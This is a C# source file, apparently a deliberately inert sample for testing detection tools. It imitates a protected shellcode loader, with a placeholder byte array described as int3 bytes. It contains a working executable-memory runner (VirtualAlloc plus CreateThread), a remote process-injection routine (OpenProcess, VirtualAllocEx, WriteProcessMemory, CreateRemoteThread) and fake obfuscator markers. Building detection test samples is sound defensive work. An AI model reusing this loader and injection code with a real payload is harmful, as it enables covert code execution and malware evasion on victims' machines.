// Inert P/Invoke "shellcode runner" shape: VirtualAlloc + copy + CreateThread
// over a static byte array, plus a process-injection set it declares. The
// array is 0xCC (int3) bytes, not code. The ConfuserEx and SuppressIldasm
// attributes are the markers a protector leaves; the build script also
// renames a few members to control characters, as protectors do.
using System;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

[assembly: ConfusedBy("ConfuserEx v1.0.0")]
[assembly: SuppressIldasm]

internal sealed class ConfusedByAttribute : Attribute
{
    public ConfusedByAttribute(string version) { }
}

namespace Runner
{
    internal static class Native
    {
        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr VirtualAlloc(IntPtr addr, UIntPtr size, uint type, uint protect);

        [DllImport("kernel32.dll")]
        public static extern IntPtr CreateThread(IntPtr attr, uint stack, IntPtr start, IntPtr param, uint flags, IntPtr id);

        [DllImport("kernel32.dll")]
        public static extern uint WaitForSingleObject(IntPtr handle, uint ms);

        [DllImport("kernel32.dll")]
        public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("kernel32.dll")]
        public static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr addr, UIntPtr size, uint type, uint protect);

        [DllImport("kernel32.dll")]
        public static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf, UIntPtr size, out UIntPtr written);

        [DllImport("kernel32.dll")]
        public static extern IntPtr CreateRemoteThread(IntPtr proc, IntPtr attr, uint stack, IntPtr start, IntPtr param, uint flags, IntPtr id);

        [DllImport("ntdll.dll")]
        public static extern int NtUnmapViewOfSection(IntPtr proc, IntPtr baseAddr);
    }

    internal static class Program
    {
        private static void Main(string[] args)
        {
            byte[] code = ObfPayloadQ7.Bytes();
            IntPtr mem = Native.VirtualAlloc(IntPtr.Zero, (UIntPtr)code.Length, 0x3000, 0x40);
            Marshal.Copy(code, 0, mem, code.Length);
            IntPtr t = Native.CreateThread(IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);
            Native.WaitForSingleObject(t, 0xFFFFFFFF);
        }

        private static void ObfInjectQ7(int pid)
        {
            byte[] code = ObfPayloadQ7.Bytes();
            IntPtr h = Native.OpenProcess(0x1F0FFF, false, pid);
            IntPtr mem = Native.VirtualAllocEx(h, IntPtr.Zero, (UIntPtr)code.Length, 0x3000, 0x40);
            UIntPtr n;
            Native.WriteProcessMemory(h, mem, code, (UIntPtr)code.Length, out n);
            Native.CreateRemoteThread(h, IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);
        }
    }

    internal static class ObfPayloadQ7
    {
        public static byte[] Bytes()
        {
            return new byte[] {
@CCBYTES@
            };
        }
    }

    internal class kQ9zXw4LpR { public int vT2mN8bYcE; }
    internal class pL3sD7fGhJ { public int wE5rT1yUiO; }
    internal class zX8cV2bNmA { public int qW4eR6tYuI; }
    internal class mN5bV7cXzL { public int aS2dF4gHjK; }
    internal class tY6uI8oPqW { public int eR3tY5uIoP; }
    internal class gH4jK6lZxC { public int vB7nM9qWeR; }
}
